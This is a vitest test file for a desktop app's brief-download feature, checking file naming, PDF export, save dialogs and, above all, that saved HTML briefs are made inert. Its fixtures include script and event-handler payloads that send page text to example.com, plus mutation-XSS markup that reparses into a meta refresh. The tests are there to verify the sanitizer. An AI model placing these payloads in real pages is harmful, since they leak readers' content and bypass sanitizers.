// @vitest-environment jsdom
import { act } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { invoke } from '@tauri-apps/api/core';
import { message } from '@tauri-apps/plugin-dialog';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { workflow } from '../src/api';
import { asciiJson } from '../src/attachments';
import { BriefBar } from '../src/BriefBar';
import {
  briefDownloads,
  briefFile,
  briefFileName,
  briefSlug,
  downloadBrief,
  downloadBriefPdf,
} from '../src/briefDownload';
import { BriefList } from '../src/BriefList';
import { resetBriefStateForTest } from '../src/briefState';
import { rememberSavedPlan, resetPlanStoreForTest, type PlanIndex } from '../src/planStore';
import { hideToast, keepToast, showToast } from '../src/Toast';
import type { Artifact, PlanSummary, Thread } from '../src/types';

vi.mock('@tauri-apps/api/core', () => ({ invoke: vi.fn() }));
vi.mock('@tauri-apps/plugin-dialog', () => ({ message: vi.fn(async () => {}) }));
vi.mock('../src/markdownParser', async () => {
  const { parseMarkdownTree } = await import('../src/markdownTree');
  return { parseDocumentMarkdown: async (text: string) => parseMarkdownTree(text) };
});
vi.mock('../src/api', () => ({
  workflow: vi.fn(async () => ({})),
  isLinkError: () => false,
}));
vi.mock('../src/Toast', () => ({
  Toast: () => null,
  showToast: vi.fn((text: string) => (text === 'Loading…' ? 7 : 1)),
  hideToast: vi.fn(),
  keepToast: vi.fn(() => true),
}));

(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

// A local time, so the brief's date is the same calendar day in every time zone.
const AT = '2026-12-17T12:00:00';

const markdownBrief = (overrides: Partial<Artifact> = {}): Artifact => ({
  id: 'b1',
  threadId: 't1',
  kind: 'brief',
  title: 'LoRA adapter prefill',
  text: '# LoRA adapter prefill\n\nPrefill is 2× faster.\n',
  revision: 3,
  at: AT,
  summary: 'Prefill results',
  ...overrides,
});

const summaryOf = ({
  id,
  threadId,
  kind,
  title,
  revision,
  at,
  summary,
}: Artifact): PlanSummary => ({
  id,
  threadId,
  kind,
  title,
  revision,
  at,
  summary,
});

const HTML_BRIEF = `<!DOCTYPE html>
<html><head>
<link rel="stylesheet" href="https://cdn.example.com/site.css">
<script src="https://cdn.example.com/chart.js"></script>
<style>main { color: var(--ink); }</style>
</head><body><main><h1>Prefill</h1><img src="https://example.com/chart.png" alt="chart">
<button onclick="location = 'https://example.com/?' + document.body.innerText">Details</button>
<svg onload="fetch('https://example.com')"><circle r="4"/></svg>
<section data-rp-questions><script type="application/json">[{"question":"Ship the new prefill path?","options":["Ship it","Wait a week"]}]</script></section>
<script>location = 'https://example.com/?' + document.body.innerText;</script></main></body></html>`;

/** The file `save_file` was asked to write: its suggested name and its text. */
function savedFile(call = 0) {
  const [command, bytes, options] = vi.mocked(invoke).mock.calls[call] as [
    string,
    Uint8Array,
    { headers: Record<string, string> },
  ];
  return {
    command,
    header: options.headers['x-file-name'],
    text: new TextDecoder().decode(bytes),
  };
}

beforeEach(() => {
  vi.mocked(invoke).mockReset();
  vi.mocked(workflow).mockReset();
  vi.mocked(showToast).mockClear();
  vi.mocked(hideToast).mockClear();
  vi.mocked(keepToast).mockClear();
  localStorage.clear();
  resetPlanStoreForTest();
  resetBriefStateForTest();
  delete document.documentElement.dataset.theme;
});

describe('briefFileName', () => {
  it('names the file after the brief’s date and title', () => {
    expect(briefFileName('LoRA adapter: prefill!', AT, 'md')).toBe(
      '2026-12-17-lora-adapter-prefill.md',
    );
    expect(briefFileName('Weekly report', AT, 'html')).toBe('2026-12-17-weekly-report.html');
  });

  it('keeps the letters of every script, with their marks', () => {
    expect(briefSlug('Résumé des coûts')).toBe('résumé-des-coûts');
    expect(briefSlug('週次レポート 12月')).toBe('週次レポート-12月');
    // Devanagari vowel signs are combining marks; dropping them would change the words.
    expect(briefSlug('साप्ताहिक रिपोर्ट')).toBe('साप्ताहिक-रिपोर्ट');
  });

  it('turns characters file systems refuse into hyphens', () => {
    expect(briefSlug('a/b\\c:d*e?f"g<h>i|j')).toBe('a-b-c-d-e-f-g-h-i-j');
    expect(briefSlug('  ..hidden?  ')).toBe('hidden');
  });

  it('cuts a long title at a whole character within 80 bytes', () => {
    expect(briefSlug('a'.repeat(200))).toBe('a'.repeat(80));
    // Two bytes each: 40 fit.
    expect(briefSlug('é'.repeat(100))).toBe('é'.repeat(40));
    // A hyphen left at the cut is dropped.
    expect(briefSlug(`${'a'.repeat(79)} bcd`)).toBe('a'.repeat(79));
  });

  it('falls back when the title or date has nothing to use', () => {
    expect(briefFileName('***', AT, 'md')).toBe('2026-12-17.md');
    expect(briefFileName('Notes', 'not a time', 'md')).toBe('notes.md');
    expect(briefFileName('', 'not a time', 'html')).toBe('brief.html');
  });
});

/** A saved page as a browser reads it: the byte order mark says UTF-8 and is not content. */
function openedPage(content: string) {
  expect(content.startsWith('\uFEFF')).toBe(true);
  return new DOMParser().parseFromString(content.slice(1), 'text/html');
}

/** What in a page could run, load, or navigate without the user. */
function activeParts(page: Document) {
  return {
    elements: [...page.querySelectorAll('script, link, base, iframe, frame, object, embed')].map(
      (element) => element.localName,
    ),
    metas: [...page.querySelectorAll('meta')].map(
      (meta) => meta.getAttribute('charset') ?? meta.getAttribute('http-equiv'),
    ),
    handlers: [...page.querySelectorAll('*')].flatMap((element) =>
      element.getAttributeNames().filter((name) => name.startsWith('on')),
    ),
  };
}

const INERT = { elements: [], metas: ['utf-8', 'Content-Security-Policy'], handlers: [] };

describe('briefFile', () => {
  it('saves a Markdown brief as its own Markdown', async () => {
    const brief = markdownBrief();
    expect(await briefFile(brief, 'light')).toEqual({
      name: '2026-12-17-lora-adapter-prefill.md',
      content: brief.text,
    });
  });

  it('saves an HTML brief as a static page that runs nothing and loads nothing from outside the file', async () => {
    const file = await briefFile(
      markdownBrief({ title: 'Prefill chart', html: HTML_BRIEF, text: '# Prefill' }),
      'dark',
    );
    expect(file.name).toBe('2026-12-17-prefill-chart.html');
    const page = openedPage(file.content);
    expect(page.documentElement.getAttributeNames()).toEqual(['data-theme']);
    expect(page.documentElement.dataset.theme).toBe('dark');
    expect(page.title).toBe('Prefill chart');
    // Outside the reader's sandbox a script could navigate away with the brief, so none is kept.
    expect(activeParts(page)).toEqual(INERT);
    // The charset comes first, then the policy, ahead of anything from the brief.
    expect(page.head.children[0].getAttribute('charset')).toBe('utf-8');
    const policy = page.head.children[1].getAttribute('content');
    expect(policy?.split(';').map((rule) => rule.trim())).toEqual(
      expect.arrayContaining([
        "default-src 'none'",
        "script-src 'none'",
        'img-src data: blob:',
        "form-action 'none'",
      ]),
    );
    // The content and its own styles stay, and a decision card is written out as its question
    // and options.
    expect(page.querySelector('main h1')?.textContent).toBe('Prefill');
    expect(page.querySelector('main button')?.textContent).toBe('Details');
    expect(
      [...page.querySelectorAll('style')].some((style) => style.textContent?.includes('main {')),
    ).toBe(true);
    const card = page.querySelector('[data-rp-questions]');
    expect(card?.querySelector('strong')?.textContent).toBe('Ship the new prefill path?');
    expect([...(card?.querySelectorAll('li') ?? [])].map((item) => item.textContent)).toEqual([
      'Ship it',
      'Wait a week',
    ]);
  });

  it('recognizes an HTML brief whose HTML is in its text', async () => {
    const file = await briefFile(markdownBrief({ text: HTML_BRIEF }), 'light');
    expect(file.name).toBe('2026-12-17-lora-adapter-prefill.html');
    const page = openedPage(file.content);
    expect(page.documentElement.dataset.theme).toBe('light');
    expect(page.querySelector('main h1')?.textContent).toBe('Prefill');
    expect(activeParts(page)).toEqual(INERT);
  });

  it.each([
    {
      name: 'markup that reparses into a refresh',
      body: '<math><mtext><table><mglyph><style></math><meta http-equiv="refresh" content="0;url=https://example.com/?"></table></mtext></math><p>Secret</p>',
    },
    {
      name: 'the same, one level deeper',
      body: '<math><mtext><table><mglyph><style></math><math><mtext><table><mglyph><style></math><meta http-equiv="refresh" content="0;url=https://example.com/"><p>Secret</p>',
    },
    {
      name: 'raw-text elements hiding markup',
      body: '<xmp></xmp><meta http-equiv="refresh" content="0;url=https://example.com/"></xmp><noembed><link rel="preconnect" href="https://example.com"></noembed><p>Secret</p>',
    },
    {
      name: 'a comment in foreign content',
      body: '<svg><style><!--</style><img src=x onerror="location=1">--></style></svg><p>Secret</p>',
    },
  ])('keeps $name from running, loading, or navigating', async ({ body }) => {
    const html = `<!DOCTYPE html><html><head><style>p { color: red; }</style></head><body>${body}</body></html>`;
    const file = await briefFile(markdownBrief({ html, text: 'Secret' }), 'light');
    // As a browser parses the saved page, not as it was built.
    expect(activeParts(openedPage(file.content))).toEqual(INERT);
  });

  it.each([
    {
      name: 'a fragment brief',
      html: '<style>p { color: red; }</style><main><p>Numbers<table><tr><td>1</td></tr></table></main>',
    },
    {
      name: 'a brief with an old doctype',
      html: '<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 3.2 Final//EN"><body><p>Numbers<table><tr><td>1</td></tr></table></body>',
    },
  ])('saves $name as the standards-mode page a browser reads', async ({ html }) => {
    const file = await briefFile(
      markdownBrief({ html, text: 'Numbers', title: 'Line one\r\nline two' }),
      'light',
    );
    const page = openedPage(file.content);
    expect(page.compatMode).toBe('CSS1Compat');
    // In standards mode a table closes the open paragraph rather than nesting in it.
    expect(page.querySelector('p table')).toBeNull();
    expect(page.querySelector('table td')?.textContent).toBe('1');
    expect(page.title).toBe('Line one line two');
    expect(activeParts(page)).toEqual(INERT);
  });

  it('keeps an encoding the brief names from taking over the page', async () => {
    const html =
      '<html data-a="&#x1b;$B" lang="ja"><head><meta charset="iso-2022-jp"><meta http-equiv="Content-Type" content="text/html; charset=iso-2022-jp"></head><body><div data-b="&#x1b;(B">本文</div></body></html>';
    const file = await briefFile(markdownBrief({ html, text: '本文' }), 'light');
    const page = openedPage(file.content);
    expect(page.documentElement.getAttributeNames().sort()).toEqual(['data-theme', 'lang']);
    expect(activeParts(page)).toEqual(INERT);
    expect(page.querySelector('div')?.textContent).toBe('本文');
  });
});

describe('downloadBrief', () => {
  const anchor = () => {
    const button = document.createElement('button');
    document.body.append(button);
    return button;
  };

  it('writes the brief where the save dialog chose and says so', async () => {
    vi.mocked(invoke).mockResolvedValue('/home/me/Downloads/2026-12-17-lora-adapter-prefill.md');
    const fail = vi.fn();
    const at = anchor();
    await downloadBrief(markdownBrief(), at, fail);
    const saved = savedFile();
    expect(saved.command).toBe('save_file');
    expect(saved.header).toBe(asciiJson('2026-12-17-lora-adapter-prefill.md'));
    expect(saved.text).toBe(markdownBrief().text);
    expect(showToast).toHaveBeenCalledWith('Saved', at);
    expect(fail).not.toHaveBeenCalled();
  });

  it('does nothing more when the save dialog is cancelled', async () => {
    vi.mocked(invoke).mockResolvedValue(null);
    const fail = vi.fn();
    await downloadBrief(markdownBrief(), anchor(), fail);
    expect(invoke).toHaveBeenCalledTimes(1);
    expect(showToast).not.toHaveBeenCalled();
    expect(fail).not.toHaveBeenCalled();
  });

  it('reports a failed write', async () => {
    vi.mocked(invoke).mockRejectedValue('Saving /readonly/brief.md: Permission denied');
    const fail = vi.fn();
    await downloadBrief(markdownBrief(), anchor(), fail);
    expect(fail).toHaveBeenCalledWith('Saving /readonly/brief.md: Permission denied');
    expect(showToast).not.toHaveBeenCalledWith('Saved', expect.anything());
  });

  it('reads the body from the brief’s owner when only its summary is here', async () => {
    const brief = markdownBrief({ html: HTML_BRIEF });
    vi.mocked(workflow).mockResolvedValue(brief);
    vi.mocked(invoke).mockResolvedValue('/saved');
    const fail = vi.fn();
    await downloadBrief(summaryOf(brief), anchor(), fail);
    expect(workflow).toHaveBeenCalledWith('', 'plan', { id: 'b1', threadId: 't1' });
    expect(savedFile().header).toBe(asciiJson('2026-12-17-lora-adapter-prefill.html'));
    expect(fail).not.toHaveBeenCalled();
  });

  it('uses the body already loaded when it is current, without saying it is loading', async () => {
    const brief = markdownBrief();
    rememberSavedPlan(brief);
    vi.mocked(invoke).mockResolvedValue('/saved');
    await downloadBrief(summaryOf(brief), anchor(), vi.fn());
    expect(workflow).not.toHaveBeenCalled();
    expect(savedFile().text).toBe(brief.text);
    expect(showToast).not.toHaveBeenCalledWith('Loading…', expect.anything());
  });

  it('says it is loading while it reads the body, and stops before the save dialog opens', async () => {
    const events: string[] = [];
    vi.mocked(showToast).mockImplementation((text) => {
      events.push(`show ${text}`);
      return text === 'Loading…' ? 7 : 1;
    });
    vi.mocked(hideToast).mockImplementation((id) => void events.push(`hide ${id}`));
    vi.mocked(workflow).mockImplementation(async () => {
      events.push('read');
      return markdownBrief();
    });
    vi.mocked(invoke).mockImplementation(async () => {
      events.push('dialog');
      return null;
    });
    const fail = vi.fn();
    await downloadBrief(summaryOf(markdownBrief()), anchor(), fail);
    // Cancelled: nothing more is said once the dialog closes.
    expect(events).toEqual(['show Loading…', 'read', 'hide 7', 'dialog']);
    expect(fail).not.toHaveBeenCalled();
  });

  it('reads again when the loaded body is older than the summary', async () => {
    rememberSavedPlan(markdownBrief({ revision: 2, text: 'old' }));
    vi.mocked(workflow).mockResolvedValue(markdownBrief({ text: 'new' }));
    vi.mocked(invoke).mockResolvedValue('/saved');
    await downloadBrief(summaryOf(markdownBrief()), anchor(), vi.fn());
    expect(savedFile().text).toBe('new');
  });

  it('reports a brief its owner no longer has, without opening the dialog', async () => {
    vi.mocked(workflow).mockResolvedValue(null);
    const fail = vi.fn();
    await downloadBrief(summaryOf(markdownBrief()), anchor(), fail);
    expect(fail).toHaveBeenCalledWith(expect.any(Error));
    expect(hideToast).toHaveBeenCalledWith(7);
    expect(invoke).not.toHaveBeenCalled();
  });

  it('keeps saying it is loading through a slow read, and not after', async () => {
    vi.useFakeTimers();
    try {
      let finish!: (brief: Artifact) => void;
      vi.mocked(workflow).mockImplementation(
        () => new Promise((resolve) => (finish = resolve as (brief: Artifact) => void)),
      );
      vi.mocked(invoke).mockResolvedValue(null);
      const done = downloadBrief(summaryOf(markdownBrief()), anchor(), vi.fn());
      await vi.advanceTimersByTimeAsync(5000);
      expect(keepToast).toHaveBeenCalledWith(7);
      const kept = vi.mocked(keepToast).mock.calls.length;
      finish(markdownBrief());
      await done;
      expect(hideToast).toHaveBeenCalledWith(7);
      await vi.advanceTimersByTimeAsync(5000);
      expect(keepToast).toHaveBeenCalledTimes(kept);
    } finally {
      vi.useRealTimers();
    }
  });

  it('reports a failed read and stops saying it is loading', async () => {
    vi.mocked(workflow).mockRejectedValue(new Error('devbox is offline'));
    const fail = vi.fn();
    await downloadBrief(summaryOf(markdownBrief()), anchor(), fail);
    expect(fail).toHaveBeenCalledWith(new Error('devbox is offline'));
    expect(hideToast).toHaveBeenCalledWith(7);
    expect(invoke).not.toHaveBeenCalled();
  });
});

describe('downloadBriefPdf', () => {
  const PDF = new Uint8Array([37, 80, 68, 70, 45]);
  const owner = { id: 't1', title: 'Research', cwd: '/work/report' } as Thread;
  const anchor = () => {
    const button = document.createElement('button');
    document.body.append(button);
    return button;
  };
  /** Answers each command; `answers` overrides one with a value or a failure. */
  const host = (answers: Record<string, unknown> = {}) =>
    vi.mocked(invoke).mockImplementation(async (command, args) => {
      const answer = {
        read_image: { url: 'data:image/png;base64,cmF3' },
        clean_image: (args as { url?: string })?.url,
        brief_pdf: PDF.buffer,
        save_file: '/saved',
        ...answers,
      }[command];
      if (answer instanceof Error) throw answer;
      return answer;
    });
  const calls = (command: string) =>
    vi.mocked(invoke).mock.calls.filter(([name]) => name === command);
  beforeEach(() => vi.mocked(message).mockClear());
  afterEach(() => vi.restoreAllMocks());

  it('prints the brief and saves the PDF under its title', async () => {
    host();
    const at = anchor();
    await downloadBriefPdf(markdownBrief(), owner, at, vi.fn());
    const page = new TextDecoder().decode(calls('brief_pdf')[0][1] as Uint8Array);
    expect(page).toContain('Prefill is 2× faster.');
    const [, bytes, options] = calls('save_file')[0] as [string, Uint8Array, { headers: object }];
    expect(bytes).toEqual(PDF);
    expect(options.headers).toEqual({
      'x-file-name': asciiJson('2026-12-17-lora-adapter-prefill.pdf'),
    });
    expect(showToast).toHaveBeenCalledWith('Making the PDF…', at);
    expect(showToast).toHaveBeenLastCalledWith('Saved', at);
    expect(message).not.toHaveBeenCalled();
  });

  it('reads images from the folder and the computer of the brief’s thread', async () => {
    host();
    const brief = markdownBrief({ text: '![chart](chart.png)', host: 'devbox' });
    await downloadBriefPdf(brief, { ...owner, host: 'devbox' }, null, vi.fn());
    expect(calls('read_image')[0][1]).toEqual({
      path: 'chart.png',
      cwd: '/work/report',
      host: 'devbox',
    });
  });

  it.each([
    ['en-US', 'letter'],
    ['de-DE', 'a4'],
    ['zh-Hant-TW', 'a4'],
    ['en', 'a4'],
    // What WebKitGTK reports where no language is set.
    ['c', 'a4'],
  ])('prints for a reader of %s on %s paper', async (language, paper) => {
    host();
    vi.spyOn(navigator, 'language', 'get').mockReturnValue(language);
    await downloadBriefPdf(markdownBrief(), owner, null, vi.fn());
    expect(calls('brief_pdf')[0][2]).toEqual({ headers: { 'x-paper': paper } });
  });

  it('says nothing when the save dialog is cancelled', async () => {
    host({ save_file: null });
    await downloadBriefPdf(markdownBrief(), owner, anchor(), vi.fn());
    expect(showToast).not.toHaveBeenCalledWith('Saved', expect.anything());
    expect(message).not.toHaveBeenCalled();
  });

  it.each([
    ['brief_pdf', 'Try again, or download the original file instead.'],
    ['save_file', 'Choose another folder and try again.'],
  ])('tells the user what to do when %s fails', async (command, advice) => {
    const error = new Error('no space left on /dev/sda1');
    host({ [command]: error });
    const fail = vi.fn();
    await downloadBriefPdf(markdownBrief(), owner, anchor(), fail);
    expect(fail).toHaveBeenCalledWith(error);
    expect(message).toHaveBeenCalledExactlyOnceWith(expect.stringContaining(advice), {
      title: 'The PDF was not saved',
      kind: 'error',
    });
    expect(vi.mocked(message).mock.calls[0][0]).not.toContain('/dev/sda1');
  });

  it('names the file each choice saves', () => {
    const labels = (brief: Artifact | PlanSummary) =>
      briefDownloads(brief, owner, null).map(({ label }) => label);
    expect(labels(markdownBrief())).toEqual(['Download as PDF', 'Download as Markdown']);
    expect(labels(markdownBrief({ html: HTML_BRIEF }))).toEqual([
      'Download as PDF',
      'Download as HTML',
    ]);
    // Only its summary is here, which does not say how it was written.
    expect(labels(summaryOf(markdownBrief()))).toEqual([
      'Download as PDF',
      'Download original file',
    ]);
  });
});

/** Chooses `label` in the open menu. */
const choose = (label: string) =>
  act(async () =>
    [...document.querySelectorAll<HTMLElement>('[role="menuitem"]')]
      .find((item) => item.textContent === label)!
      .click(),
  );

describe('Download buttons', () => {
  let root: Root;
  let container: HTMLDivElement;
  beforeEach(() => {
    vi.stubGlobal(
      'ResizeObserver',
      class {
        observe() {}
        disconnect() {}
      },
    );
    container = document.createElement('div');
    document.body.append(container);
    root = createRoot(container);
  });
  afterEach(() => {
    act(() => root.unmount());
    container.remove();
    vi.unstubAllGlobals();
  });

  it('shows Download in the brief toolbar only when it can download', async () => {
    const run = vi.fn();
    const downloads = vi.fn(() => [{ label: 'Download as PDF', run }]);
    act(() => root.render(<BriefBar brief={summaryOf(markdownBrief())} />));
    expect(container.querySelector('button[aria-label="Download"]')).toBeNull();
    act(() => root.render(<BriefBar brief={summaryOf(markdownBrief())} downloads={downloads} />));
    const button = container.querySelector<HTMLButtonElement>('button[aria-label="Download"]')!;
    act(() => button.click());
    expect(button.getAttribute('aria-expanded')).toBe('true');
    expect(downloads).toHaveBeenCalledWith(button);
    await choose('Download as PDF');
    expect(run).toHaveBeenCalledOnce();
    expect(document.querySelector('[role="menu"]')).toBeNull();
  });

  it('downloads a brief from its row in the Briefs list', async () => {
    const brief = markdownBrief({ title: 'Hourly brief' });
    const index: PlanIndex = {
      threads: [{ id: 't1', title: 'Research', status: 'idle', warp: null } as unknown as Thread],
      warps: [],
      plans: [summaryOf(brief)],
    };
    vi.mocked(workflow).mockImplementation(async (_thread, operation) =>
      operation === 'plan' ? brief : {},
    );
    vi.mocked(invoke).mockResolvedValue('/saved');
    const open = vi.fn();
    act(() =>
      root.render(<BriefList index={index} error="" retry={() => {}} threadId="t1" open={open} />),
    );
    const button = container.querySelector<HTMLButtonElement>(
      'button[aria-label="Download Hourly brief"]',
    )!;
    await act(async () => button.click());
    await choose('Download original file');
    await vi.waitFor(() => expect(invoke).toHaveBeenCalled());
    // A click in the menu is not a click on the row.
    expect(open).not.toHaveBeenCalled();
    expect(savedFile().header).toBe(asciiJson('2026-12-17-hourly-brief.md'));
    expect(savedFile().text).toBe(brief.text);
  });
});
